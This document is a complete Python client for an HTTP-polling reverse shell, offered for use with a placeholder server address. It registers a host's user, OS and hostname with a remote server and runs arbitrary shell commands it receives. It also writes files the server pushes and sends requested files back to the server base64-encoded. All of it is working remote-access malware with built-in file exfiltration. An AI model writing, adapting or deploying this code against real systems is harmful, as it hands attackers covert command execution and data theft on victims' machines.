import requests
import subprocess
import platform
import os
import time
import base64
import uuid

class HTTPReverseShell:
    def __init__(self, server_url, poll_interval=2):
        self.server_url = server_url.rstrip('/')
        self.session_id = str(uuid.uuid4())[:8]
        self.poll_interval = poll_interval
        self.session = requests.Session()
        
    def get_system_info(self):
        """Gather system information"""
        try:
            return {
                'os': f"{platform.system()} {platform.release()}",
                'user': os.getlogin() if hasattr(os, 'getlogin') else 'unknown',
                'cwd': os.getcwd(),
                'hostname': platform.node()
            }
        except:
            return {}
    
    def register(self):
        """Register with server"""
        try:
            info = self.get_system_info()
            response = self.session.post(
                f"{self.server_url}/register",
                json={'session_id': self.session_id, 'info': info},
                timeout=5
            )
            return response.status_code == 200
        except:
            return False
    
    def execute_command(self, command):
        """Execute shell command"""
        try:
            if command.startswith('cd '):
                path = command[3:].strip()
                os.chdir(path)
                return f"Changed to: {os.getcwd()}\n", ""
            
            if platform.system() == 'Windows':
                result = subprocess.run(
                    command, shell=True, capture_output=True,
                    text=True, timeout=30
                )
            else:
                result = subprocess.run(
                    ['/bin/sh', '-c', command],
                    capture_output=True, text=True, timeout=30
                )
            
            return result.stdout, result.stderr
            
        except subprocess.TimeoutExpired:
            return "", "Command timeout (30s)\n"
        except Exception as e:
            return "", f"Error: {str(e)}\n"
    
    def handle_upload(self, cmd_data):
        """Handle file upload from server"""
        try:
            filename = cmd_data.get('filename')
            file_data = base64.b64decode(cmd_data.get('data'))
            
            with open(filename, 'wb') as f:
                f.write(file_data)
            
            return f"File received: {filename}\n", ""
        except Exception as e:
            return "", f"Upload error: {str(e)}\n"
    
    def handle_download(self, cmd_data):
        """Handle file download to server"""
        try:
            filepath = cmd_data.get('path')
            
            if not os.path.exists(filepath):
                return "", f"File not found: {filepath}\n"
            
            with open(filepath, 'rb') as f:
                file_data = base64.b64encode(f.read()).decode('utf-8')
            
            # Send file to server
            response = self.session.post(
                f"{self.server_url}/download",
                json={
                    'session_id': self.session_id,
                    'filename': os.path.basename(filepath),
                    'data': file_data
                },
                timeout=30
            )
            
            if response.status_code == 200:
                return f"File uploaded: {filepath}\n", ""
            else:
                return "", "Upload failed\n"
                
        except Exception as e:
            return "", f"Download error: {str(e)}\n"
    
    def send_result(self, output, error):
        """Send command result to server"""
        try:
            self.session.post(
                f"{self.server_url}/result",
                json={
                    'session_id': self.session_id,
                    'output': output,
                    'error': error
                },
                timeout=5
            )
        except:
            pass
    
    def poll_commands(self):
        """Poll for commands from server"""
        try:
            response = self.session.post(
                f"{self.server_url}/poll",
                json={'session_id': self.session_id},
                timeout=5
            )
            
            if response.status_code == 200:
                data = response.json()
                return data.get('command')
            
        except:
            pass
        
        return None
    
    def run(self):
        """Main client loop"""
        # Register with server
        while not self.register():
            time.sleep(5)
        
        # Main command loop
        while True:
            try:
                command = self.poll_commands()
                
                if command:
                    cmd_type = command.get('type')
                    
                    if cmd_type == 'exec':
                        output, error = self.execute_command(command.get('cmd'))
                        self.send_result(output, error)
                    
                    elif cmd_type == 'upload':
                        output, error = self.handle_upload(command)
                        self.send_result(output, error)
                    
                    elif cmd_type == 'download':
                        output, error = self.handle_download(command)
                        self.send_result(output, error)
                
                time.sleep(self.poll_interval)
                
            except KeyboardInterrupt:
                break
            except Exception:
                time.sleep(self.poll_interval)

if __name__ == '__main__':
    SERVER_URL = "http://192.168.0.18:8080"  # Change to your server
    
    client = HTTPReverseShell(SERVER_URL, poll_interval=2)
    client.run()